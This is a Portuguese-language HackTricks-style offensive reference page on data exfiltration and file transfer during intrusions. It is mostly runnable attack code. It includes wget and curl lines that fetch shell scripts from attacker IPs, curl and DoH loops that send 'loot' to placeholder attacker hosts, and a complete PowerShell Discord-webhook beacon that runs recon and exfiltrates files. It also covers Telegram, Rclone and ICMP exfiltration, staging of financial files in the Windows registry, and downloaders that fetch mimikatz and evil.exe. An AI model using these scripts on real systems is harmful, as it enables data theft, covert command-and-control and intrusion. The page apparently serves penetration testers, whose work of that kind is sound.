# <span class="translation-source-anchor" id="exfiltration"></span>Exfiltração

{{#include ../banners/hacktricks-training.md}}

> [!TIP]
> Para ver um exemplo completo de preparação de dados roubados em `C:\Users\Public` e exfiltração com o Rclone para imitar backups legítimos, consulte o fluxo de trabalho abaixo.

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/dll-hijacking/advanced-html-staged-dll-sideloading.md
{{#endref}}

## <span class="translation-source-anchor" id="commonly-whitelisted-domains-to-exfiltrate-information"></span>Domínios comumente permitidos em listas de permissões para exfiltrar informações

Consulte [https://lots-project.com/](https://lots-project.com/) para encontrar domínios comumente permitidos em listas de permissões que podem ser usados indevidamente

## <span class="translation-source-anchor" id="copypaste-base64"></span>Copiar\&Colar Base64

**Linux**

```bash
base64 -w0 <file> #Encode file
base64 -d file #Decode file
```

**Windows**

```
certutil -encode payload.dll payload.b64
certutil -decode payload.b64 payload.dll
```

## HTTP

**Linux**

```bash
wget 10.10.14.14:8000/tcp_pty_backconnect.py -O /dev/shm/.rev.py
wget 10.10.14.14:8000/tcp_pty_backconnect.py -P /dev/shm
curl 10.10.14.14:8000/shell.py -o /dev/shm/shell.py
fetch 10.10.14.14:8000/shell.py #FreeBSD
```

**Windows**

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64
bitsadmin /transfer transfName /priority high http://example.com/examplefile.pdf C:\downloads\examplefile.pdf

#PS
(New-Object Net.WebClient).DownloadFile("http://10.10.14.2:80/taskkill.exe","C:\Windows\Temp\taskkill.exe")
Invoke-WebRequest "http://10.10.14.2:80/taskkill.exe" -OutFile "taskkill.exe"
wget "http://10.10.14.2/nc.bat.exe" -OutFile "C:\ProgramData\unifivideo\taskkill.exe"

Import-Module BitsTransfer
Start-BitsTransfer -Source $url -Destination $output
#OR
Start-BitsTransfer -Source $url -Destination $output -Asynchronous
```

### <span class="translation-source-anchor" id="upload-files"></span>Enviar arquivos

- [**SimpleHttpServerWithFileUploads**](https://gist.github.com/UniIsland/3346170)
- [**SimpleHttpServer imprimindo GET e POST (também cabeçalhos)**](https://gist.github.com/carlospolop/209ad4ed0e06dd3ad099e2fd0ed73149)
- Módulo Python [uploadserver](https://pypi.org/project/uploadserver/):

```bash
# Listen to files
python3 -m pip install --user uploadserver
python3 -m uploadserver
# With basic auth:
# python3 -m uploadserver --basic-auth hello:world

# Send a file
curl -X POST http://HOST/upload -H -F 'files=@file.txt'
# With basic auth:
# curl -X POST http://HOST/upload -H -F 'files=@file.txt' -u hello:world
```

### <span class="translation-source-anchor" id="https-server"></span>**Servidor HTTPS**

```python
# from https://gist.github.com/dergachev/7028596
# taken from http://www.piware.de/2011/01/creating-an-https-server-in-python/
# generate server.xml with the following command:
#    openssl req -new -x509 -keyout server.pem -out server.pem -days 365 -nodes
# run as follows:
#    python simple-https-server.py
# then in your browser, visit:
#    https://localhost:443

### PYTHON 2
import BaseHTTPServer, SimpleHTTPServer
import ssl

httpd = BaseHTTPServer.HTTPServer(('0.0.0.0', 443), SimpleHTTPServer.SimpleHTTPRequestHandler)
httpd.socket = ssl.wrap_socket (httpd.socket, certfile='./server.pem', server_side=True)
httpd.serve_forever()
###

### PYTHON3
from http.server import HTTPServer, BaseHTTPRequestHandler
import ssl

httpd = HTTPServer(('0.0.0.0', 443), BaseHTTPRequestHandler)
httpd.socket = ssl.wrap_socket(httpd.socket, certfile="./server.pem", server_side=True)
httpd.serve_forever()
###

### USING FLASK
from flask import Flask, redirect, request
from urllib.parse import quote
app = Flask(__name__)
@app.route('/')
def root():
    print(request.get_json())
    return "OK"
if __name__ == "__main__":
    app.run(ssl_context='adhoc', debug=True, host="0.0.0.0", port=8443)
###
```

### HTTP/3 / QUIC

Se os controles de saída estiverem ajustados para inspecionar o **TCP/443** clássico, mas forem permissivos com **UDP/443**, forçar o uso de **HTTP/3** pode transferir os dados por **QUIC** , em vez de TLS sobre TCP. O endpoint do invasor precisa oferecer suporte nativo a HTTP/3 (por exemplo, um proxy reverso ou endpoint de upload que já anuncie `Alt-Svc: h3`).

```bash
# Strict: fail if QUIC/H3 is not available
curl --http3-only -T loot.7z https://attacker-h3.example/upload

# Opportunistic: prefer H3, but fall back to h2/h1 if QUIC fails
curl --http3 -T loot.7z https://attacker-h3.example/upload

# Learn the server's Alt-Svc advertisement and reuse it
curl --alt-svc /tmp/altsvc.cache https://attacker-h3.example/
curl --alt-svc /tmp/altsvc.cache -T loot.7z https://attacker-h3.example/upload
```

Um artigo de pesquisa de 2025 (QUIC-Exfil) concluiu que os cabeçalhos criptografados do QUIC e as alterações dinâmicas de endereço podem dificultar a detecção de exfiltração no nível do firewall em comparação com canais baseados em TLS ou DNS, e demonstrou um método baseado em endereço preferencial do servidor que disfarça a exfiltração como migração de conexão no lado do servidor.<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="pre-signed--delegated-object-storage-uploads"></span>Uploads para armazenamento de objetos com URLs pré-assinadas ou delegadas

Quando é possível gerar ou obter um **URL assinado** de curta duração, a vítima só precisa de um cliente HTTPS comum. Isso evita instalar SDKs de nuvem ou credenciais de longa duração no host.<sup>[[8]](#references)</sup> Também pode se misturar ao tráfego comum de armazenamento de objetos.

**Linux / macOS (AWS S3 `PUT` pré-assinado)**

```bash
curl -X PUT -T loot.7z \
  -H 'Content-Type: application/octet-stream' \
  'https://bucket.s3.amazonaws.com/case123/loot.7z?<presigned-query>'
```

**Windows PowerShell (AWS S3 `PUT` pré-assinado)**

```powershell
Invoke-WebRequest -Method Put -InFile .\loot.7z `
  -ContentType 'application/octet-stream' `
  -Uri $presignedUrl
```

**URL SAS do Azure Blob**

```bash
curl -X PUT --data-binary @loot.7z \
  -H 'x-ms-blob-type: BlockBlob' \
  -H 'Content-Type: application/octet-stream' \
  'https://acct.blob.core.windows.net/container/loot.7z?<sas>'
```

Notes:
- URLs pré-assinadas / tokens SAS geralmente definem o **caminho**, o **método HTTP** e a **expiração**.<sup>[[8]](#references)[[10]](#references)</sup>
- Para Azure Blob `Put Blob`, `x-ms-blob-type: BlockBlob` é obrigatório.<sup>[[10]](#references)</sup>
- Esse padrão funciona bem com `curl`, `Invoke-WebRequest` ou qualquer implante personalizado capaz de emitir um `PUT` HTTPS bruto.

### goshs

[goshs](https://github.com/patrickhener/goshs) é uma alternativa em binário único a `python3 -m http.server`.<sup>[[4]](#references)</sup>
Oferece suporte a upload, download, WebDAV, SFTP, SMB, TLS, autenticação, links de compartilhamento e recursos de colaboração OOB (DNS, SMTP, captura de hashes NTLM).<sup>[[4]](#references)</sup>

```bash
# Serve current directory on port 8000
goshs

# Serve with HTTPS (self-signed)
goshs -s -ss

# Serve with basic auth
goshs -b user:password

# Upload-only mode
goshs -uo

# Read-only mode
goshs -ro

# Capture SMB NTLM hashes
goshs -smb -smb-domain CORP

# DNS callback server
goshs -dns -dns-ip 10.10.10.10

# SMTP callback server
goshs -smtp -smtp-domain [REDACTED]

# Tunnel via localhost.run (no port forwarding needed)
goshs -tunnel
```

## <span class="translation-source-anchor" id="webhooks-discordslackteams-for-c2--data-exfiltration"></span>Webhooks (Discord/Slack/Teams) para C2 e exfiltração de dados

Webhooks são endpoints HTTPS somente para gravação que aceitam JSON e partes opcionais de arquivos. Geralmente são permitidos em domínios SaaS confiáveis e não exigem chaves OAuth/API, o que os torna úteis para sinalização e exfiltração com pouca fricção.<sup>[[5]](#references)[[6]](#references)</sup>

Ideias principais:
- Endpoint: o Discord usa https://discord.com/api/webhooks/<id>/<token>
- POST multipart/form-data com uma parte chamada payload_json contendo {"content":"..."} e partes de arquivo opcionais chamadas file.
- Padrão de ciclo do operador: sinalização periódica -> reconhecimento de diretórios -> exfiltração direcionada de arquivos -> despejo de reconhecimento -> pausa. HTTP 204 NoContent/200 OK confirma a entrega.

PoC em PowerShell (Discord):

```powershell
# 1) Configure webhook and optional target file
$webhook = "https://discord.com/api/webhooks/YOUR_WEBHOOK_HERE"
$target  = Join-Path $env:USERPROFILE "Documents\SENSITIVE_FILE.bin"

# 2) Reuse a single HttpClient
$client = [System.Net.Http.HttpClient]::new()

function Send-DiscordText {
    param([string]$Text)
    $payload = @{ content = $Text } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($payload, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] text -> $($resp.StatusCode)"
}

function Send-DiscordFile {
    param([string]$Path, [string]$Name)
    if (-not (Test-Path $Path)) { return }
    $bytes = [System.IO.File]::ReadAllBytes($Path)
    $fileContent = New-Object System.Net.Http.ByteArrayContent(,$bytes)
    $fileContent.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::Parse("application/octet-stream")
    $json = @{ content = ":package: file exfil: $Name" } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($json, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $mp.Add($fileContent, "file", $Name)
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] file $Name -> $($resp.StatusCode)"
}

# 3) Beacon/recon/exfil loop
$ctr = 0
while ($true) {
    $ctr++
    # Beacon
    $beacon = "━━━━━━━━━━━━━━━━━━`n:satellite: Beacon`n```User: $env:USERNAME`nHost: $env:COMPUTERNAME```"
    Send-DiscordText -Text $beacon

    # Every 2nd: quick folder listing
    if ($ctr % 2 -eq 0) {
        $dirs = @("Documents","Desktop","Downloads","Pictures")
        $acc = foreach ($d in $dirs) {
            $p = Join-Path $env:USERPROFILE $d
            $items = Get-ChildItem -Path $p -ErrorAction SilentlyContinue | Select-Object -First 3 -ExpandProperty Name
            if ($items) { "`n$d:`n - " + ($items -join "`n - ") }
        }
        Send-DiscordText -Text (":file_folder: **User Dirs**`n━━━━━━━━━━━━━━━━━━`n```" + ($acc -join "") + "```")
    }

    # Every 3rd: targeted exfil
    if ($ctr % 3 -eq 0) { Send-DiscordFile -Path $target -Name ([IO.Path]::GetFileName($target)) }

    # Every 4th: basic recon
    if ($ctr % 4 -eq 0) {
        $who = whoami
        $ip  = ipconfig | Out-String
        $tmp = Join-Path $env:TEMP "recon.txt"
        "whoami:: $who`r`nIPConfig::`r`n$ip" | Out-File -FilePath $tmp -Encoding utf8
        Send-DiscordFile -Path $tmp -Name "recon.txt"
    }

    Start-Sleep -Seconds 20
}
```

Notes:
- Padrões semelhantes se aplicam a outras plataformas de colaboração (Slack/Teams) usando os respectivos webhooks de entrada; ajuste a URL e o esquema JSON conforme necessário.
- Para análise DFIR de artefatos de cache do Discord Desktop e recuperação de webhooks/API, consulte a página relacionada abaixo.<sup>[[7]](#references)</sup>

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/discord-cache-forensics.md
{{#endref}}

## <span class="translation-source-anchor" id="telegram-bot-api-file-upload"></span>Upload de arquivos pela API de bots do Telegram

Arquivos preparados podem ser arquivados e enviados por HTTPS para um chat do Telegram com o método `sendDocument` da Bot API. O caso citado usou esse canal para exfiltrar arquivos compactados.<sup>[[16]](#references)[[17]](#references)</sup>

O remetente precisa de um token de bot válido e de um chat de destino onde o bot possa publicar. Informe o chat como `chat_id` e o arquivo local como o campo `document` de multipart/form-data. A API hospedada atualmente limita os documentos a 50 MB; verifique o campo JSON `ok` para diferenciar o sucesso de um erro da API.<sup>[[18]](#references)</sup>

```bash
curl -sS -X POST "https://api.telegram.org/bot${BOT_TOKEN}/sendDocument" \
  -F "chat_id=${CHAT_ID}" \
  -F 'document=@./archive.zip'
```

## <span class="translation-source-anchor" id="registry-artifacts-as-a-return-channel"></span>Artefatos de registro como canal de retorno

Quando o código já é executado em um worker de compilação ou documentação e consegue se autenticar em um registro de pacotes, o próprio registro pode servir como canal de retorno. Nos exemplos do GemStuffer, um payload criou uma **nova gem** com arquivos de resposta obtidos e tentou enviá-la por meio de `/api/v1/gems` do RubyGems; outro gravou a resposta obtida em `README.md`, removeu seu carregador `.yardopts`, e tentou publicar uma **nova versão da mesma gem**. Isso é diferente de um hook executado durante a instalação e requer uma credencial de publicação válida e acesso de saída ao registro.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

Uma segunda variante usava a **configuração de webhook do registro como armazenamento**, não como callback de saída. Ela compactava uma resposta com zlib, codificava-a em Base64 seguro para URL, removia o preenchimento e a dividia em segmentos numerados de URL com no máximo 220 caracteres. Com uma chave autorizada a gerenciar webhooks, `POST /api/v1/web_hooks` aceita `gem_name` e `url`; `GET /api/v1/web_hooks.json` lista os URLs salvos para essa conta. Os segmentos numerados e um marcador de fim permitem que um leitor autorizado reconstrua os dados. O host `example.com` do exemplo era apenas um espaço reservado dentro do valor salvo, não uma evidência de um endpoint C2 funcional ou de uma entrega bem-sucedida.<sup>[[13]](#references)[[14]](#references)</sup>

```text
POST /api/v1/web_hooks   gem_name=<owned-gem>&url=https://example.com/A000/<chunk>/
GET  /api/v1/web_hooks.json   # read stored URLs using the same account's key
```

Para o caminho de execução inicial do [YARD `.yardopts`](../pentesting-web/dependency-confusion.md#related-pattern-package-controlled-documentation-builds), o canal do registro é apenas uma possibilidade posterior à execução. É preciso observar separadamente um `POST` bem-sucedido ou um artefato legível posterior; os exemplos citados mostram principalmente tentativas de publicação e registro.<sup>[[12]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="windows-registry-values-for-staging-and-return"></span>Valores do Registro do Windows para preparação e retorno

Com execução de código em um host Windows e permissão para gravar em uma chave HKLM, o conteúdo dos arquivos pode ser preparado em valores `REG_SZ` em vez de arquivos separados. No fluxo de trabalho relatado, o PowerShell selecionava até 40 arquivos por extensão e tamanho, codificava-os em Base64 e armazenava o caminho original e o conteúdo codificado de cada um em um valor numerado sob `HKLM:\SOFTWARE`. Também gravava um valor de contagem. Isso é **preparação local**, não exfiltração pelo próprio Registro; o relatório descreve cópias SMB separadas e um carregamento HTTP.<sup>[[15]](#references)</sup>

O mesmo relatório descreve uma tentativa distinta com credenciais de backup, executada via DCOM/CIM e que usava o Registro Remoto para retornar resultados de `HKLM\SOFTWARE\VC31`. O resultado era desconhecido. O exemplo abreviado abaixo ilustra o padrão de preparação de arquivos financeiros, não aquele caminho de retorno anterior.<sup>[[15]](#references)</sup>

```powershell
$files = Get-ChildItem '<share>' -Recurse -File | Where-Object {
    $_.Length -gt 0 -and $_.Length -lt 700KB -and
    $_.Extension -match '\.(txt|csv|xls|xlsx|pdf|docx)$'
} | Select-Object -First 40
$n = 0
foreach ($f in $files) {
    $n++
    $b64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes($f.FullName))
    if ($b64.Length -lt 900000) {
        New-ItemProperty -Path HKLM:\SOFTWARE -Name ('FIN{0:D3}' -f $n) -Value ($f.FullName + '|' + $b64) -PropertyType String -Force | Out-Null
    }
}
New-ItemProperty -Path HKLM:\SOFTWARE -Name FINCOUNT -Value $n -PropertyType String -Force | Out-Null
```

Os nomes dos valores são arbitrários. Nesse padrão, o contador é incrementado **antes** da verificação do tamanho codificado. O script relatado também suprimia erros de gravação. Assim, `FINCOUNT` registra os arquivos considerados, não necessariamente os valores gravados; verifique quais valores realmente existem.<sup>[[15]](#references)</sup> Para um caminho de retorno diferente, consulte [a recuperação da saída WMI do Impacket](../windows-hardening/lateral-movement/wmiexec.md#impacket-wmi-output-retrieval).

## <span class="translation-source-anchor" id="rclone-cloudobject-storage-exfiltration"></span>Rclone (exfiltração para armazenamento em nuvem/objetos)

Operadores modernos costumam **preparar os dados roubados localmente** e, em seguida, usar o [Rclone](https://rclone.org/) para fazer a transferência parecer uma tarefa normal de backup ou sincronização. Um padrão prático é:

1. Um remoto normal (`s3`, `webdav`, `drive`, `mega`, ...)
2. Um wrapper `crypt` para que **o conteúdo e os nomes dos arquivos sejam criptografados no cliente**
3. Um wrapper `chunker` opcional caso o provedor imponha limites de tamanho de objeto ou você queira unidades de envio menores

```bash
# 1) Create the storage backend remote (interactive)
rclone config              # ex: remote

# 2) Wrap it with client-side encryption
rclone config              # ex: secret -> remote:path

# 3) Optional: create a chunker overlay for large objects
rclone config              # ex: overlay -> secret:

# 4) Upload staged data
rclone copy /loot secret:$(hostname)-$(date +%F) \
  --transfers 2 --checkers 2 --bwlimit 4M
# If you created the chunker wrapper, upload to overlay:... instead
```

Notes:
- `crypt` pode criptografar tanto o conteúdo quanto os nomes dos arquivos.<sup>[[3]](#references)</sup>
- `chunker` divide arquivos grandes de forma transparente e os remonta durante o download.<sup>[[11]](#references)</sup>
- `rclone.conf` armazena segredos de `crypt` de forma **ofuscada** , sem oferecer proteção robusta em repouso.<sup>[[3]](#references)</sup> Para operações de curta duração, prefira uma configuração temporária dedicada e remova-a depois. Se precisar mantê-lo por mais tempo, prefira o gerenciamento criptografado da configuração (`RCLONE_CONFIG_PASS` / `--password-command`) a deixar um `rclone.conf` desprotegido no disco.<sup>[[11]](#references)</sup>
- Se o destino já sincroniza com **OneDrive**, **Google Drive** ou **Dropbox**, copiar os arquivos obtidos para o diretório sincronizado pode aproveitar um cliente já aprovado, em vez de instalar um novo binário de transferência.

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/local-cloud-storage.md
{{#endref}}

## FTP

### <span class="translation-source-anchor" id="ftp-server-python"></span>Servidor FTP (Python)

```bash
pip3 install pyftpdlib
python3 -m pyftpdlib -p 21
```

### <span class="translation-source-anchor" id="ftp-server-nodejs"></span>Servidor FTP (NodeJS)

```
sudo npm install -g ftp-srv --save
ftp-srv ftp://0.0.0.0:9876 --root /tmp
```

### <span class="translation-source-anchor" id="ftp-server-pure-ftp"></span>Servidor FTP (pure-ftp)

```bash
apt-get update && apt-get install pure-ftp
```

```bash
#Run the following script to configure the FTP server
#!/bin/bash
groupadd ftpgroup
useradd -g ftpgroup -d /dev/null -s /etc ftpuser
pure-pwd useradd fusr -u ftpuser -d /ftphome
pure-pw mkdb
cd /etc/pure-ftpd/auth/
ln -s ../conf/PureDB 60pdb
mkdir -p /ftphome
chown -R ftpuser:ftpgroup /ftphome/
/etc/init.d/pure-ftpd restart
```

### <span class="translation-source-anchor" id="windows-client"></span>Cliente **Windows**

```bash
#Work well with python. With pure-ftp use fusr:ftp
echo open 10.11.0.41 21 > ftp.txt
echo USER anonymous >> ftp.txt
echo anonymous >> ftp.txt
echo bin >> ftp.txt
echo GET mimikatz.exe >> ftp.txt
echo bye >> ftp.txt
ftp -n -v -s:ftp.txt
```

## SMB

Kali como servidor

```bash
kali_op1> impacket-smbserver -smb2support kali `pwd` # Share current directory
kali_op2> smbserver.py -smb2support name /path/folder # Share a folder
#For new Win10 versions
impacket-smbserver -smb2support -user test -password test test `pwd`
```

Ou crie um compartilhamento SMB **usando o Samba**:

```bash
apt-get install samba
mkdir /tmp/smb
chmod 777 /tmp/smb
#Add to the end of /etc/samba/smb.conf this:
[public]
    comment = Samba on Ubuntu
    path = /tmp/smb
    read only = no
    browsable = yes
    guest ok = Yes
#Start samba
service smbd restart
```

Windows

```bash
CMD-Wind> \\10.10.14.14\path\to\exe
CMD-Wind> net use z: \\10.10.14.14\test /user:test test #For SMB using credentials

WindPS-1> New-PSDrive -Name "new_disk" -PSProvider "FileSystem" -Root "\\10.10.14.9\kali"
WindPS-2> cd new_disk:
```

### goshs
[goshs](https://github.com/patrickhener/goshs) é uma alternativa de binário único que disponibiliza arquivos por SMB e captura hashes NTLM dos clientes que se conectam.<sup>[[4]](#references)</sup>

```bash
# Start SMB server with NTLM hash capture
goshs -smb -smb-domain CORP

# Also works for plain HTTP file serving
goshs
```

## SCP

O invasor precisa ter o SSHd em execução.

```bash
scp <username>@<Attacker_IP>:<directory>/<filename>
```

## SSHFS

Se a vítima tiver SSH, o invasor poderá montar um diretório da vítima no próprio sistema.

```bash
sudo apt-get install sshfs
sudo mkdir /mnt/sshfs
sudo sshfs -o allow_other,default_permissions <Target username>@<Target IP address>:<Full path to folder>/ /mnt/sshfs/
```

## NC

```bash
nc -lvnp 4444 > new_file
nc -vn <IP> 4444 < exfil_file
```

## /dev/tcp

### <span class="translation-source-anchor" id="download-file-from-victim"></span>Baixar arquivo da vítima

```bash
nc -lvnp 80 > file #Inside attacker
cat /path/file > /dev/tcp/10.10.10.10/80 #Inside victim
```

### <span class="translation-source-anchor" id="upload-file-to-victim"></span>Enviar arquivo para a vítima

```bash
nc -w5 -lvnp 80 < file_to_send.txt # Inside attacker
# Inside victim
exec 6< /dev/tcp/10.10.10.10/4444
cat <&6 > file.txt
```

graças a **@BinaryShadow\_**

## **ICMP**

```bash
# To exfiltrate the content of a file via pings you can do:
xxd -p -c 4 /path/file/exfil | while read line; do ping -c 1 -p $line <IP attacker>; done
#This will 4bytes per ping packet (you could probably increase this until 16)
```

```python
from scapy.all import *
#This is ippsec receiver created in the HTB machine Mischief
def process_packet(pkt):
    if pkt.haslayer(ICMP):
        if pkt[ICMP].type == 0:
            data = pkt[ICMP].load[-4:] #Read the 4bytes interesting
            print(f"{data.decode('utf-8')}", flush=True, end="")

sniff(iface="tun0", prn=process_packet)
```

## <span class="translation-source-anchor" id="dns-over-https-doh"></span>DNS sobre HTTPS (DoH)

Se o DNS clássico por UDP/53 gerar muito tráfego ou estiver bloqueado, mas as conexões HTTPS de saída forem amplamente permitidas, o padrão habitual de exfiltração por meio de rótulos DNS pode ser encapsulado em solicitações **DoH** para um resolvedor público. Mantenha cada rótulo bem abaixo do limite de 63 bytes e use um alfabeto seguro para DNS, como Base32.

```bash
# Encode -> split into DNS-safe labels -> send via DoH
base32 -w0 /tmp/loot.bin | tr -d '=' | tr 'A-Z' 'a-z' | fold -w32 | \
  nl -nrz -w4 -s. | while read chunk; do
    curl --http2 -s \
      -H 'accept: application/dns-json' \
      "https://dns.google/resolve?name=${chunk}.exf.attacker.tld&type=TXT" \
      >/dev/null
  done
```

No servidor DNS autoritativo de `exf.attacker.tld`, ordene as consultas pelo prefixo numérico e reconstrua o fluxo Base32. Isso mantém o transporte dentro do HTTPS até o resolvedor, em vez de usar o DNS clássico por UDP/53.<sup>[[2]](#references)</sup>

Para ferramentas completas de tunelamento DNS bidirecional (`iodine`, `dnscat2`, etc.), consulte [a página de tunelamento](tunneling-and-port-forwarding.md).

## **SMTP**

Se você consegue enviar dados para um servidor SMTP, pode criar um servidor SMTP para receber os dados com Python:

```bash
sudo python -m smtpd -n -c DebuggingServer :25
```

### goshs

O [goshs](https://github.com/patrickhener/goshs) pode iniciar rapidamente um servidor SMTP para capturar retornos de chamada por e-mail durante cenários de exfiltração OOB.<sup>[[4]](#references)</sup>

```bash
# Start SMTP callback server
goshs -smtp -smtp-domain [REDACTED]
```

Os e-mails recebidos e os retornos de chamada são exibidos diretamente na saída do terminal.
Pode ser combinado com o servidor de retorno de chamada DNS para cobertura OOB completa:

```bash
# DNS + SMTP combined
goshs -dns -dns-ip 10.10.10.10 -smtp -smtp-domain [REDACTED]
```

## TFTP

Por padrão no XP e no 2003 (em outros sistemas, precisa ser adicionado explicitamente durante a instalação)

No Kali, **inicie o servidor TFTP**:

```bash
#I didn't get this options working and I prefer the python option
mkdir /tftp
atftpd --daemon --port 69 /tftp
cp /path/tp/nc.exe /tftp
```

**Servidor TFTP em Python:**

```bash
pip install ptftpd
ptftpd -p 69 tap0 . # ptftp -p <PORT> <IFACE> <FOLDER>
```

Na **máquina vítima**, conecte-se ao servidor Kali:

```bash
tftp -i <KALI-IP> get nc.exe
```

## PHP

Baixe um arquivo com uma linha de código PHP:

```bash
echo "<?php file_put_contents('nameOfFile', fopen('http://192.168.1.102/file', 'r')); ?>" > down2.php
```

## VBScript

```bash
Attacker> python -m SimpleHTTPServer 80
```

**Vítima**

```bash
echo strUrl = WScript.Arguments.Item(0) > wget.vbs
echo StrFile = WScript.Arguments.Item(1) >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DEFAULT = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PRECONFIG = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DIRECT = 1 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PROXY = 2 >> wget.vbs
echo Dim http, varByteArray, strData, strBuffer, lngCounter, fs, ts >> wget.vbs
echo Err.Clear >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set http = CreateObject("WinHttp.WinHttpRequest.5.1") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("WinHttp.WinHttpRequest") >> wget.vbs
echo If http Is Nothing Then Set http =CreateObject("MSXML2.ServerXMLHTTP") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("Microsoft.XMLHTTP") >> wget.vbs
echo http.Open "GET", strURL, False >> wget.vbs
echo http.Send >> wget.vbs
echo varByteArray = http.ResponseBody >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set fs = CreateObject("Scripting.FileSystemObject") >> wget.vbs
echo Set ts = fs.CreateTextFile(StrFile, True) >> wget.vbs
echo strData = "" >> wget.vbs
echo strBuffer = "" >> wget.vbs
echo For lngCounter = 0 to UBound(varByteArray) >> wget.vbs
echo ts.Write Chr(255 And Ascb(Midb(varByteArray,lngCounter + 1, 1))) >> wget.vbs
echo Next >> wget.vbs
echo ts.Close >> wget.vbs
```

```bash
cscript wget.vbs http://10.11.0.5/evil.exe evil.exe
```

## Debug.exe

O programa `debug.exe` não só permite inspecionar binários, como também tem a **capacidade de reconstruí-los a partir de hexadecimal**. Isso significa que, fornecendo o conteúdo hexadecimal de um binário, o `debug.exe` pode gerar o arquivo binário. No entanto, é importante observar que o debug.exe tem uma **limitação: só pode montar arquivos de até 64 KB**.<sup>[[1]](#references)</sup>

```bash
# Reduce the size
upx -9 nc.exe
wine exe2bat.exe nc.exe nc.txt
```

Em seguida, copie e cole o texto no shell do Windows, e um arquivo chamado nc.exe será criado.

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Transferindo arquivos para o Windows](https://chryzsh.gitbooks.io/pentestbook/content/transfering_files_to_windows.html)
- [2] [Google Public DNS - DNS sobre HTTPS (DoH)](https://developers.google.com/speed/public-dns/docs/doh)
- [3] [Backend `crypt` do Rclone](https://rclone.org/crypt/)
- [4] [goshs](https://github.com/patrickhener/goshs)
- [5] [Discord como C2 e as evidências em cache deixadas para trás](https://www.pentestpartners.com/security-blog/discord-as-a-c2-and-the-cached-evidence-left-behind/)
- [6] [Webhooks do Discord – Executar webhook](https://discord.com/developers/docs/resources/webhook#execute-webhook)
- [7] [Suíte forense do Discord (analisador de cache)](https://github.com/jwdfir/discord_cache_parser)
- [8] [Carregamento de objetos com URLs pré-assinadas - Amazon S3](https://docs.aws.amazon.com/AmazonS3/latest/userguide/PresignedUrlUploadObject.html)
- [9] [QUIC-Exfil: explorando o recurso de endereço preferencial do servidor do QUIC para realizar ataques de exfiltração de dados](https://arxiv.org/abs/2505.05292)
- [10] [Put Blob (API REST) - Armazenamento do Azure](https://learn.microsoft.com/en-us/rest/api/storageservices/put-blob)
- [11] [Documentação do Rclone](https://rclone.org/docs/#configuration-encryption)
- [12] [RubyHack – investigação do RubyGems e do RubyDoc](https://www.rubyhack.ai/)
- [13] [Pesquisa de segurança da JFrog – análise do GemStuffer](https://research.jfrog.com/post/gemstuffer-openai-rubygems)
- [14] [API do RubyGems.org – métodos de gem e webhook](https://guides.rubygems.org/rubygems-org-api/)
- [15] [Bitdefender – 3AM atinge escolas europeias](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)
- [16] [Virus Bulletin - Gorbag: Orcs na fronteira (artigo técnico)](https://virusbulletin.com/uploads/pdf/conference/vb2026/papers/Gorbag-Orcs-at-the-border.pdf)
- [17] [Pesquisa da ESET - Gorbag: Orcs na fronteira coletando informações de inteligência da Ucrânia](https://welivesecurity.com/en/eset-research/gorbag-orcs-border-harvesting-intelligence-ukraine)
- [18] [API de bots do Telegram - sendDocument](https://core.telegram.org/bots/api#senddocument)
